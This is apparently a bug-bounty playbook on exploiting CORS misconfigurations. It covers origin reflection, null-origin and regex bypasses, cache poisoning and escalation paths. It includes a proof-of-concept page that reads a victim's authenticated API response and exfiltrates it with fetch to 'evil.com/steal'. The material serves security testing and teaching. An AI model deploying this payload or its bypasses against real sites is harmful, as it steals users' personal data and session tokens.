# 🌐 CORS Misconfiguration — Cross-Origin Data Theft

CORS (Cross-Origin Resource Sharing) controls which domains can read responses from your API. Misconfigurations — reflecting any origin, trusting `null`, weak regex — let attackers steal sensitive data cross-origin with a simple JavaScript fetch from their malicious page. It's the modern equivalent of CSRF but for data exfiltration.

## Triggers — What to Look For

- **`Access-Control-Allow-Origin` reflects the request `Origin` header** — test with `Origin: https://evil.com`
- **`Access-Control-Allow-Credentials: true` present** — this is what makes it exploitable (sends cookies)
- **API endpoints returning JSON with sensitive data** — account info, tokens, PII behind authentication
- **`null` origin allowed** — sandboxed iframes and `data:` URIs send `Origin: null`
- **Regex-based origin validation** — `*.example.com` patterns often have bypass via `notexample.com` or `example.com.evil.com`
- **Internal/staging APIs with relaxed CORS** — `Access-Control-Allow-Origin: *` on authenticated endpoints

## Mind Training — Patterns from Real Bugs

1. **"Origin header reflected directly in ACAO with credentials"** → Send `Origin: https://evil.com` → response contains `Access-Control-Allow-Origin: https://evil.com` + `Access-Control-Allow-Credentials: true`. Attacker's page can now read the full authenticated response. (Corben Leo — $2,000+ multiple programs; one of the most common CORS findings)

2. **"Regex checks for domain suffix, not exact match"** → Validation uses `endsWith('trusted.com')` — bypassed with `Origin: https://attackertrusted.com`. Similarly, `contains('trusted')` bypassed with `https://trusted.evil.com`. ($4,000 — Slack, reported by multiple researchers)

3. **"null origin trusted — exploitable via sandboxed iframe"** → Server allows `Origin: null`. Attacker creates `<iframe sandbox="allow-scripts" src="data:text/html,<script>fetch(...)">` — sandboxed iframe sends `Origin: null` and reads the response. (James Kettle research — PortSwigger, $3,000+ across programs)

4. **"Subdomain wildcard + XSS on any subdomain = CORS bypass"** → CORS allows `*.example.com`. Find XSS on `blog.example.com` or `support.example.com` → use that XSS to make cross-origin requests to `api.example.com` with full credentials. ($5,000 — combines two findings into Critical)

5. **"Pre-flight bypass: simple requests don't trigger OPTIONS"** → GET requests with standard headers skip pre-flight checks entirely. If the sensitive endpoint responds to GET with CORS headers, no OPTIONS check protects it. Many developers assume pre-flight always runs. ($2,000-$5,000 — common misunderstanding)

6. **"CORS on internal network endpoints"** → External attacker's page makes request to `http://192.168.1.1/admin/api` — if the internal service has `Access-Control-Allow-Origin: *`, the response is readable. Employee visits malicious page → attacker reads internal data. (Bitwarden report by flashmob — $5,000)

7. **"HTTP origin trusted when app is HTTPS"** → CORS allows `http://example.com` alongside `https://example.com`. MITM attacker on the network injects JS on the HTTP page → reads authenticated data from HTTPS API cross-origin. ($2,500 — downgraded if HSTS is present but still valid in some contexts)

8. **"Vary: Origin header missing → cache poisoning CORS"** → Server reflects Origin in ACAO but response is cached without `Vary: Origin`. Attacker requests endpoint with `Origin: evil.com` → cache stores ACAO with evil.com → all subsequent requests (even same-origin) get the attacker's ACAO header. Cache + CORS = mass exploit. ($6,000 — chained finding)

9. **"Wildcard `*` with credentials doesn't work — but `null` does"** → Browsers block `ACAO: *` with `credentials: true`. Devs switch to reflecting origin or allowing `null` thinking it's restrictive. Both are equally exploitable. (Educational pattern — seen in 100+ programs)

10. **"GraphQL introspection endpoint with CORS misconfig"** → GraphQL endpoint at `/graphql` has origin reflection + credentials. Attacker reads entire schema introspection including mutations, then executes state-changing operations cross-origin. ($4,000-$8,000 — multiple SaaS programs)


## If You See X -> Test for Y Patterns

| If you see... | Test for... | Real report reference |
|:---|:---|:---|
| API endpoint returning JSON with sensitive data | CORS origin reflection | Corben Leo, $2,000+ multiple |
| `Access-Control-Allow-Origin: *` with credentials | Test if credentials actually sent | Multiple programs |
| `Origin: null` accepted | Exploit via sandboxed iframe | PortSwigger research |
| Regex origin check: `*.example.com` | Bypass: notexample.com | Slack, $4,000 |
| Internal network endpoints | CORS on internal services | Bitwarden, $5,000 |
| GraphQL endpoint | CORS introspection + mutation | Multiple SaaS, $4K-$8K |
| HTTPS app with HTTP origin allowed | MITM CORS bypass | Multiple programs |
| Missing `Vary: Origin` header | Cache poisoning CORS headers | Chained finding |

## Real-World Attack Flow: CORS Origin Reflection

```
Step 1: Test for origin reflection
Request:
GET /api/user/profile
Host: target.com
Origin: https://evil.com

Response:
Access-Control-Allow-Origin: https://evil.com
Access-Control-Allow-Credentials: true
{"email": "victim@email.com", "ssn": "123-45-6789"}

Step 2: Create PoC HTML
<html>
<body>
<script>
var xhr = new XMLHttpRequest();
xhr.open('GET', 'https://target.com/api/user/profile', true);
xhr.withCredentials = true;
xhr.onload = function() {
    fetch('https://evil.com/steal?data=' + encodeURIComponent(xhr.responseText));
};
xhr.send();
</script>
</body>
</html>

Step 3: Host PoC on evil.com and trick victim to visit
Victim visits: https://evil.com/exploit.html
-> Browser sends authenticated request to target.com
-> CORS headers allow reading the response
-> Response data exfiltrated to attacker's server
```

## Bypass Techniques

| Origin sent | Server allows? | Exploitation |
|:---|:---|:---|
| `https://evil.com` | If reflected -> direct exploit | Simple fetch() with credentials |
| `null` | If allowed -> sandboxed iframe | `<iframe sandbox="allow-scripts" src="data:text/html,...">` |
| `https://evil.com.example.com` | If regex checks suffix | Attacker registers evil.com.example.com |
| `https://attacker.com` | If regex checks prefix | `startsWith("example")` bypass |
| `https://target.com.malicious.com` | If regex is weak | Domain confusion |
| HTTP origin on HTTPS site | If HTTP allowed | MITM attack on HTTP pages |

## Validation Checklist

- [ ] **Confirm reflection**: Send `Origin: https://your-domain.com` → verify ACAO reflects it
- [ ] **Credentials flag**: Confirm `Access-Control-Allow-Credentials: true` is present — without this, cookies aren't sent and exploitation requires other token delivery
- [ ] **Sensitive data in response**: The endpoint must return data worth stealing (PII, tokens, account details) — not just public info
- [ ] **Build working PoC**: Create HTML page with `fetch()` or `XMLHttpRequest` that demonstrates cross-origin data read
- [ ] **Test from different origin**: Actually host PoC on a different domain and confirm the data is readable

## Escalation Paths

- **Origin reflection → Cross-origin data theft**: Read authenticated API responses containing PII, API keys, session tokens
- **CORS + Subdomain XSS → Full ATO**: XSS on trusted subdomain → read CSRF tokens, change email/password via API
- **CORS + Cache poisoning → Mass exploitation**: Poison cached CORS headers → every user's browser sends their data to attacker
- **Internal network CORS → Intranet pivot**: Employee visits attacker page → reads internal admin panels, service configs, credentials
- **CORS on WebSocket upgrade**: Some apps check CORS on HTTP but not WebSocket — upgrade connection to steal real-time data

## NEXT — Related Classes

- **→ 04-xss.md** — XSS on a trusted subdomain turns partial CORS into full exploitation
- **→ 17-cache-poisoning.md** — Missing `Vary: Origin` creates cache-based CORS poisoning
- **→ 16-oauth-oidc.md** — CORS misconfig on OAuth callback endpoints enables token theft
